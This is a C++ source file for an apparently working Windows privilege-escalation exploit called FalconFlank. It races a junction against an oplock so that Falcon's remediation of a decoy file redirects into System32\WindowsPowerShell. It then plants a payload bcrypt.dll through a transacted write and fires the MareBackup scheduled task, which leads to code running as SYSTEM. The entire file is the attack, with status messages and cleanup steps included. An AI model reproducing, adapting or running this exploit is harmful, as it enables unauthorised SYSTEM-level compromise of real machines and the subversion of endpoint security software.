#define _CRT_SECURE_NO_WARNINGS
#include <iostream>
#include <Windows.h>
#include <winioctl.h>
#include <cstring>
#include <string>
#include <winternl.h>
#include <combaseapi.h>
#include <evntprov.h>
#include <vector>
#include <initguid.h>
#include <ole2.h>
#include <taskschd.h>
#include <comdef.h>
#include <ktmw32.h>
#include <conio.h>
#pragma comment(lib, "ole32.lib")
#include "doc.h"
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "ktmw32.lib")

#define ALL_SHARING FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE


#define targetdll L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\bcrypt.dll"

#ifndef IO_REPARSE_TAG_MOUNT_POINT
#define IO_REPARSE_TAG_MOUNT_POINT (0xA0000003L)
#endif

#ifndef FSCTL_SET_REPARSE_POINT_EX
#define FSCTL_SET_REPARSE_POINT_EX \
    CTL_CODE(FILE_DEVICE_FILE_SYSTEM, 259, METHOD_BUFFERED, FILE_SPECIAL_ACCESS)
#endif

typedef struct _REPARSE_DATA_BUFFER {
    ULONG  ReparseTag;
    USHORT ReparseDataLength;
    USHORT Reserved;
    union {
        struct {
            USHORT SubstituteNameOffset;
            USHORT SubstituteNameLength;
            USHORT PrintNameOffset;
            USHORT PrintNameLength;
            ULONG  Flags;
            WCHAR  PathBuffer[1];
        } SymbolicLinkReparseBuffer;
        struct {
            USHORT SubstituteNameOffset;
            USHORT SubstituteNameLength;
            USHORT PrintNameOffset;
            USHORT PrintNameLength;
            WCHAR  PathBuffer[1];
        } MountPointReparseBuffer;
        struct {
            UCHAR DataBuffer[1];
        } GenericReparseBuffer;
    } DUMMYUNIONNAME;
} REPARSE_DATA_BUFFER, * PREPARSE_DATA_BUFFER;

typedef struct _REPARSE_DATA_BUFFER_EX {
    ULONG     Flags;
    ULONG     ExistingReparseTag;
    GUID      ExistingReparseGuid;
    ULONGLONG Reserved;
    union {
        REPARSE_DATA_BUFFER      ReparseDataBuffer;
        REPARSE_GUID_DATA_BUFFER ReparseGuidDataBuffer;
    } DUMMYUNIONNAME;
} REPARSE_DATA_BUFFER_EX, * PREPARSE_DATA_BUFFER_EX;


typedef struct _FILE_RENAME_INFORMATION {
#if (_WIN32_WINNT >= _WIN32_WINNT_WIN10_RS1)
    union {
        BOOLEAN ReplaceIfExists;  // FileRenameInformation
        ULONG Flags;              // FileRenameInformationEx
    } DUMMYUNIONNAME;
#else
    BOOLEAN ReplaceIfExists;
#endif
    HANDLE RootDirectory;
    ULONG FileNameLength;
    WCHAR FileName[1];
} FILE_RENAME_INFORMATION, * PFILE_RENAME_INFORMATION;

NTSTATUS(NTAPI* _NtSetInformationFile)(
    _In_ HANDLE FileHandle,
    _Out_ PIO_STATUS_BLOCK IoStatusBlock,
    _In_reads_bytes_(Length) PVOID FileInformation,
    _In_ ULONG Length,
    _In_ FILE_INFORMATION_CLASS FileInformationClass
    ) = (NTSTATUS(NTAPI*)(
        _In_ HANDLE FileHandle,
        _Out_ PIO_STATUS_BLOCK IoStatusBlock,
        _In_reads_bytes_(Length) PVOID FileInformation,
        _In_ ULONG Length,
        _In_ FILE_INFORMATION_CLASS FileInformationClass
        ))GetProcAddress(GetModuleHandle(L"ntdll.dll"), "NtSetInformationFile");


// How long to wait (ms) for the payload DLL to connect back to the pipe before
// giving up. Launching the task and loading the dll normally takes a few
// seconds, so 60 is a generous default.
#define PIPE_WAIT_MS 60000

// Best-effort deletion of an NT-native path. The entry is removed once the
// handle closes (FILE_DELETE_ON_CLOSE). FILE_OPEN_REPARSE_POINT guarantees
// that for the decoy junction the reparse point itself is deleted instead of
// anything it points at, so this is safe to use on the decoy tree.
static void NtDeleteOnClose(const wchar_t* ntPath, bool directory)
{
    UNICODE_STRING path = { 0 };
    RtlInitUnicodeString(&path, ntPath);
    OBJECT_ATTRIBUTES attr = { 0 };
    InitializeObjectAttributes(&attr, &path, OBJ_CASE_INSENSITIVE, NULL, NULL);
    IO_STATUS_BLOCK ios = { 0 };
    HANDLE h = NULL;
    ULONG options = FILE_OPEN_REPARSE_POINT | FILE_DELETE_ON_CLOSE |
        (directory ? FILE_DIRECTORY_FILE : FILE_NON_DIRECTORY_FILE);
    NTSTATUS st = NtCreateFile(&h, DELETE | SYNCHRONIZE, &attr, &ios, NULL,
        FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_OPEN, options, NULL, NULL);
    if (!st)
        CloseHandle(h);
}


int wmain(int argc, wchar_t* argv[])
{
    // Optional command line tuning: pass a custom remediation window in
    // milliseconds (e.g. FalconFlank.exe 4000) if Falcon needs longer to pick
    // up the decoy document. The default preserves the original 2 second window.
    DWORD remediationWaitMs = 2000;
    if (argc > 1)
    {
        DWORD parsed = wcstoul(argv[1], NULL, 10);
        if (parsed)
            remediationWaitMs = parsed;
    }

    if (!_NtSetInformationFile)
    {
        printf("[-] Failed to resolve NtSetInformationFile from ntdll.dll.\n");
        return 1;
    }

    HRESULT hr = CoInitialize(NULL);
    if (FAILED(hr))
    {
        printf("[-] CoInitialize failed, error : 0x%0.8X\n", hr);
        return 1;
    }
    SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);
    SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_TIME_CRITICAL);

    HANDLE hpipe = CreateNamedPipe(L"\\??\\pipe\\FALCONFLANK", PIPE_ACCESS_DUPLEX | FILE_FLAG_FIRST_PIPE_INSTANCE | FILE_FLAG_OVERLAPPED, NULL, 1, NULL, NULL, NULL, NULL);
    if (hpipe == INVALID_HANDLE_VALUE)
    {
        printf("[-] Failed to create the FALCONFLANK named pipe, error : %d\n", GetLastError());
        CoUninitialize();
        return 1;
    }

    // Pre-flight: make sure the trigger task exists before anything is touched
    // on disk, so unsupported systems fail cleanly with nothing left behind.
    ITaskService* pTaskSvc = NULL;
    hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, IID_ITaskService, (void**)&pTaskSvc);
    if (FAILED(hr))
    {
        printf("[-] Failed to initialize task scheduler COM server, error : 0x%0.8X\n", hr);
        CloseHandle(hpipe);
        CoUninitialize();
        return 1;
    }
    hr = pTaskSvc->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
    if (FAILED(hr))
    {
        printf("[-] Failed to connect to task scheduler service, error : 0x%0.8X\n", hr);
        pTaskSvc->Release();
        CloseHandle(hpipe);
        CoUninitialize();
        return 1;
    }
    ITaskFolder* taskfolder = NULL;
    hr = pTaskSvc->GetFolder((BSTR)L"\\Microsoft\\Windows\\Application Experience", &taskfolder);
    if (FAILED(hr) || !taskfolder)
    {
        printf("[-] Failed to get task scheduler folder, error : 0x%0.8X\n", hr);
        pTaskSvc->Release();
        CloseHandle(hpipe);
        CoUninitialize();
        return 1;
    }
    IRegisteredTask* taskex = NULL;
    hr = taskfolder->GetTask((BSTR)L"MareBackup", &taskex);
    if (FAILED(hr) || !taskex)
    {
        printf("[-] The \\\\Microsoft\\\\Windows\\\\Application Experience\\\\MareBackup task does not exist on this system, aborting.\n");
        taskfolder->Release();
        pTaskSvc->Release();
        CloseHandle(hpipe);
        CoUninitialize();
        return 1;
    }
    printf("[*] Pre-flight OK: MareBackup trigger task found, starting the exploit chain.\n");

    wchar_t rptarget[] = { L"\\SystemRoot\\System32\\WindowsPowerShell" };
    std::wstring targetPath = rptarget;
    const std::wstring substituteName = targetPath;
    const std::wstring printName = targetPath;

    const USHORT nameBytes = static_cast<USHORT>(
        (substituteName.size() + 1 + printName.size() + 1) * sizeof(WCHAR));

    // Bytes from the start of MountPointReparseBuffer to its PathBuffer field
    // (i.e. the size of its four USHORT header members) - computed instead
    // of hardcoded, in case of future struct changes.
    const USHORT mountPointHeader = static_cast<USHORT>(
        FIELD_OFFSET(REPARSE_DATA_BUFFER, MountPointReparseBuffer.PathBuffer) -
        FIELD_OFFSET(REPARSE_DATA_BUFFER, MountPointReparseBuffer));

    const USHORT reparseDataLength = static_cast<USHORT>(mountPointHeader + nameBytes);

    const size_t exHeaderSize = FIELD_OFFSET(REPARSE_DATA_BUFFER_EX, ReparseDataBuffer);
    const size_t rdbHeaderSize = FIELD_OFFSET(REPARSE_DATA_BUFFER, MountPointReparseBuffer.PathBuffer);
    const size_t totalSize = exHeaderSize + rdbHeaderSize + nameBytes;

    std::vector<BYTE> buffer(totalSize, 0);
    auto* rdbEx = reinterpret_cast<PREPARSE_DATA_BUFFER_EX>(buffer.data());

    rdbEx->Flags = 0;
    rdbEx->ExistingReparseTag = 0;  // require the directory to have no reparse tag yet
    rdbEx->Reserved = 0;

    REPARSE_DATA_BUFFER& rdb = rdbEx->ReparseDataBuffer;
    rdb.ReparseTag = IO_REPARSE_TAG_MOUNT_POINT;
    rdb.ReparseDataLength = reparseDataLength;
    rdb.Reserved = 0;

    auto& mp = rdb.MountPointReparseBuffer;
    mp.SubstituteNameOffset = 0;
    mp.SubstituteNameLength = static_cast<USHORT>(substituteName.size() * sizeof(WCHAR));
    mp.PrintNameOffset = static_cast<USHORT>(mp.SubstituteNameLength + sizeof(WCHAR));
    mp.PrintNameLength = static_cast<USHORT>(printName.size() * sizeof(WCHAR));

    wchar_t* pathBuf = mp.PathBuffer;
    memcpy(pathBuf, substituteName.c_str(), mp.SubstituteNameLength);
    pathBuf[substituteName.size()] = L'\0';

    BYTE* printDst = reinterpret_cast<BYTE*>(pathBuf) + mp.PrintNameOffset;
    memcpy(printDst, printName.c_str(), mp.PrintNameLength);
    *reinterpret_cast<wchar_t*>(printDst + mp.PrintNameLength) = L'\0';


    GUID guid = { 0 };
    OLECHAR* cch = NULL;
    CoCreateGuid(&guid);
    StringFromCLSID(guid, &cch);
    IO_STATUS_BLOCK iostat = { 0 };
    wchar_t workdir[MAX_PATH] = { 0 };
    ExpandEnvironmentStrings(L"\\??\\%TEMP%\\Flanker_", workdir, MAX_PATH);
    wcscat(workdir, cch);
    CoTaskMemFree(cch);
    UNICODE_STRING _workdirpath = { 0 };
    RtlInitUnicodeString(&_workdirpath, workdir);
    OBJECT_ATTRIBUTES objattr = { 0 };
    InitializeObjectAttributes(&objattr, &_workdirpath, OBJ_CASE_INSENSITIVE, NULL, NULL);
    HANDLE hworkdir = NULL;
    NTSTATUS stat = NtCreateFile(&hworkdir, GENERIC_ALL | SYNCHRONIZE, &objattr, &iostat, NULL, FILE_ATTRIBUTE_DIRECTORY, ALL_SHARING, FILE_CREATE, FILE_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT, NULL, NULL);
    if (stat)
    {
        printf("Error 0x%0.8X creating work directory %ws\n", stat, workdir);
        return 1;
    }
    iostat = { 0 };
    UNICODE_STRING windir = { 0 };
    RtlInitUnicodeString(&windir, L"WindowsPowerShell");
    OBJECT_ATTRIBUTES objattr2 = { 0 };
    InitializeObjectAttributes(&objattr2, &windir, OBJ_CASE_INSENSITIVE, hworkdir, NULL);
    HANDLE hwindir = NULL;
    stat = NtCreateFile(&hwindir, GENERIC_ALL | SYNCHRONIZE, &objattr2, &iostat, NULL, FILE_ATTRIBUTE_DIRECTORY, ALL_SHARING, FILE_CREATE, FILE_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT, NULL, NULL);
    if (stat)
    {
        printf("Error 0x%0.8X creating windows directory %ws\n", stat, windir.Buffer);
        return 1;
    }
    iostat = { 0 };
    UNICODE_STRING sys32 = { 0 };
    RtlInitUnicodeString(&sys32, L"v1.0");
    OBJECT_ATTRIBUTES objattr3 = { 0 };
    InitializeObjectAttributes(&objattr3, &sys32, OBJ_CASE_INSENSITIVE, hwindir, NULL);
    HANDLE hsys32dir = NULL;
    stat = NtCreateFile(&hsys32dir, GENERIC_ALL | SYNCHRONIZE, &objattr3, &iostat, NULL, FILE_ATTRIBUTE_DIRECTORY, ALL_SHARING, FILE_CREATE, FILE_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT, NULL, NULL);
    if (stat)
    {
        printf("Error 0x%0.8X creating system32 directory %ws\n", stat, sys32.Buffer);
        return 1;
    }
    UNICODE_STRING flankfile = { 0 };
    RtlInitUnicodeString(&flankfile, L"bcrypt.dll");
    OBJECT_ATTRIBUTES objattr4 = { 0 };
    InitializeObjectAttributes(&objattr4, &flankfile, OBJ_CASE_INSENSITIVE, hsys32dir, NULL);
    HANDLE hflanker = NULL;
    stat = NtCreateFile(&hflanker, GENERIC_ALL | SYNCHRONIZE, &objattr4, &iostat, NULL, FILE_ATTRIBUTE_NORMAL, ALL_SHARING, FILE_SUPERSEDE, FILE_NON_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT, NULL, NULL);
    if (stat)
    {
        printf("Error 0x%0.8X creating %ws\n", stat, flankfile.Buffer);
        return 1;
    }
    DWORD retb = 0;
    OVERLAPPED ovp1 = { 0 };
    ovp1.hEvent = CreateEvent(NULL, FALSE, FALSE, NULL);
    if (!WriteFile(hflanker, rawData, sizeof(rawData), &retb, &ovp1))
    {
        if (GetLastError() != ERROR_IO_PENDING) {
            printf("Failed to write data to target file, error : %d\n", GetLastError());
            return 1;
        }
    }

    OVERLAPPED ovoplock = { 0 };
    REQUEST_OPLOCK_INPUT_BUFFER opin = { 0 };
    opin.StructureLength = sizeof(opin);
    opin.StructureVersion = REQUEST_OPLOCK_CURRENT_VERSION;
    opin.RequestedOplockLevel = OPLOCK_LEVEL_CACHE_READ | OPLOCK_LEVEL_CACHE_HANDLE;
    opin.Flags = REQUEST_OPLOCK_INPUT_FLAG_REQUEST;
    REQUEST_OPLOCK_OUTPUT_BUFFER opout = { 0 };
    opout.StructureLength = sizeof(opout);
    opout.StructureVersion = REQUEST_OPLOCK_CURRENT_VERSION;
    DWORD cb = 0;
    ovoplock.hEvent = CreateEvent(NULL, FALSE, FALSE, NULL);
    if (!DeviceIoControl(hflanker, FSCTL_REQUEST_OPLOCK, &opin, sizeof(opin), &opout, sizeof(opout), &cb, &ovoplock)) {
        if (GetLastError() != ERROR_IO_PENDING) {
            printf("Failed to create oplock, error : %d\n", GetLastError());
            return 1;
        }
    }
    HANDLE hflanker2 = NULL;
    stat = NtCreateFile(&hflanker2, GENERIC_READ | SYNCHRONIZE, &objattr4, &iostat, NULL, FILE_ATTRIBUTE_NORMAL, ALL_SHARING, FILE_OPEN, FILE_NON_DIRECTORY_FILE | FILE_OPEN_REPARSE_POINT, NULL, NULL);
    if (stat)
    {
        printf("Error 0x%0.8X creating %ws\n", stat, flankfile.Buffer);
        return 1;
    }
    CloseHandle(hflanker2);
    WaitForSingleObject(ovoplock.hEvent, INFINITE);
    CloseHandle(hflanker);

    printf("[*] Oplock stage complete, marking the decoy directory and setting the junction...\n");

    FILE_DISPOSITION_INFO_EX fdiex = { 0 };
    fdiex.Flags = 0x1 | 0x2;
    int markAttempts = 0;
    do {
        stat = _NtSetInformationFile(hsys32dir, &iostat, &fdiex, sizeof(fdiex), (FILE_INFORMATION_CLASS)64);
    } while (stat && ++markAttempts < 100);
    if (stat)
    {
        printf("[-] Failed to mark the decoy directory for deletion, NTSTATUS : 0x%0.8X\n", stat);
        return 1;
    }
    CloseHandle(hsys32dir);
    int reparseAttempts = 0;
    while (!DeviceIoControl(hwindir, FSCTL_SET_REPARSE_POINT_EX, buffer.data(), static_cast<DWORD>(totalSize), NULL, NULL, NULL, NULL) && ++reparseAttempts < 100);
    if (reparseAttempts >= 100)
    {
        printf("[-] Failed to set the junction reparse point, error : %d\n", GetLastError());
        return 1;
    }
    printf("[*] Junction set - waiting %lu ms for Falcon to remediate the decoy document...\n", remediationWaitMs);
    Sleep(remediationWaitMs);
    HANDLE htrans = CreateTransaction(NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    if (htrans == INVALID_HANDLE_VALUE)
    {
        printf("[-] Failed to create the KTM transaction, error : %d\n", GetLastError());
        return 1;
    }
    hflanker = CreateFileTransacted(targetdll, GENERIC_READ | GENERIC_WRITE, ALL_SHARING, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL,htrans,NULL,NULL);
    if (hflanker == INVALID_HANDLE_VALUE)
    {
        printf("[-] Exploit failed: could not open the target file transacted (the race window was missed), error : %d\n", GetLastError());
        printf("[*] The decoy tree was left behind and can be removed manually: %ws\n", workdir);
        CloseHandle(htrans);
        return 1;
    }
    printf("[+] Transacted write window open, writing the payload dll...\n");
    if (!SetEndOfFile(hflanker))
        printf("[*] Note: could not truncate the target file (error : %d); the payload will simply overwrite it.\n", GetLastError());
    LARGE_INTEGER li = { 0 };
    li.QuadPart = sizeof(FlankerDll);
    HANDLE hmap = CreateFileMapping(hflanker, NULL, PAGE_READWRITE, li.HighPart, li.LowPart,NULL);
    if (!hmap)
    {
        printf("[-] Failed to create the file mapping, error : %d\n", GetLastError());
        RollbackTransaction(htrans);
        CloseHandle(hflanker);
        CloseHandle(htrans);
        return 1;
    }
    void* buff = MapViewOfFile(hmap, FILE_MAP_READ | FILE_MAP_WRITE, NULL, NULL, NULL);
    if (!buff)
    {
        printf("[-] Failed to map the target file, error : %d\n", GetLastError());
        CloseHandle(hmap);
        RollbackTransaction(htrans);
        CloseHandle(hflanker);
        CloseHandle(htrans);
        return 1;
    }
    memmove(buff, FlankerDll, sizeof(FlankerDll));
    if (!FlushFileBuffers(hflanker))
        printf("[*] Note: FlushFileBuffers failed (error : %d); the transaction commit will still persist the write.\n", GetLastError());
    UnmapViewOfFile(buff);
    CloseHandle(hmap);

    if (!CommitTransaction(htrans))
    {
        printf("[-] Failed to commit the transaction, error : %d\n", GetLastError());
        CloseHandle(hflanker);
        CloseHandle(htrans);
        return 1;
    }
    CloseHandle(hflanker);
    CloseHandle(htrans);
    printf("[+] Payload committed to the target dll, triggering the MareBackup task...\n");

    // The task objects were validated during pre-flight; just fire the task.
    IRunningTask* runningtask = NULL;
    hr = taskex->Run(_variant_t(), &runningtask);
    if (FAILED(hr))
    {
        printf("[-] Failed to run the MareBackup scheduled task, error : 0x%0.8X\n", hr);
        return 1;
    }
    printf("[+] MareBackup triggered, waiting up to %d seconds for the payload to signal the pipe...\n", PIPE_WAIT_MS / 1000);




    OVERLAPPED ovconn = { 0 };
    ovconn.hEvent = CreateEvent(NULL, FALSE, FALSE, NULL);
    bool payloadConnected = false;
    if (ConnectNamedPipe(hpipe, &ovconn) || GetLastError() == ERROR_PIPE_CONNECTED)
    {
        payloadConnected = true;
    }
    else if (GetLastError() == ERROR_IO_PENDING)
    {
        if (WaitForSingleObject(ovconn.hEvent, PIPE_WAIT_MS) == WAIT_OBJECT_0)
            payloadConnected = true;
    }
    if (!payloadConnected)
    {
        printf("[-] The payload did not connect to the pipe within %d seconds, the dll load most likely failed.\n", PIPE_WAIT_MS / 1000);
        printf("[*] The payload dll is still in place at: %ws\n", targetdll);
        printf("[*] Restore or remove it manually, and remove the decoy tree: %ws\n", workdir);
        CancelIo(hpipe);
        CloseHandle(ovconn.hEvent);
        CloseHandle(hpipe);
        taskex->Release();
        taskfolder->Release();
        pTaskSvc->Release();
        CoUninitialize();
        return 1;
    }
    CloseHandle(ovconn.hEvent);
    CloseHandle(hpipe);
    printf("[+] Payload connected to the pipe, code is now running as SYSTEM.\n");

    CloseHandle(hwindir);
    CloseHandle(hworkdir);
    Sleep(1000);
    if (!DeleteFile(targetdll))
        printf("[*] The dropped dll is still in use by the payload process; remove it manually once it exits.\n");

    // Best-effort cleanup of the decoy tree so nothing is left behind in the
    // temp directory. The junction is opened with FILE_OPEN_REPARSE_POINT so
    // only the reparse point itself is removed, never anything behind it.
    wchar_t junctionPath[MAX_PATH] = { 0 };
    wcscpy(junctionPath, workdir);
    wcscat(junctionPath, L"\\WindowsPowerShell");
    NtDeleteOnClose(junctionPath, true);
    NtDeleteOnClose(workdir, true);

    if (runningtask)
        runningtask->Release();
    taskex->Release();
    taskfolder->Release();
    pTaskSvc->Release();
    CoUninitialize();
    printf("[+] Done.\n");
    return 0;
}
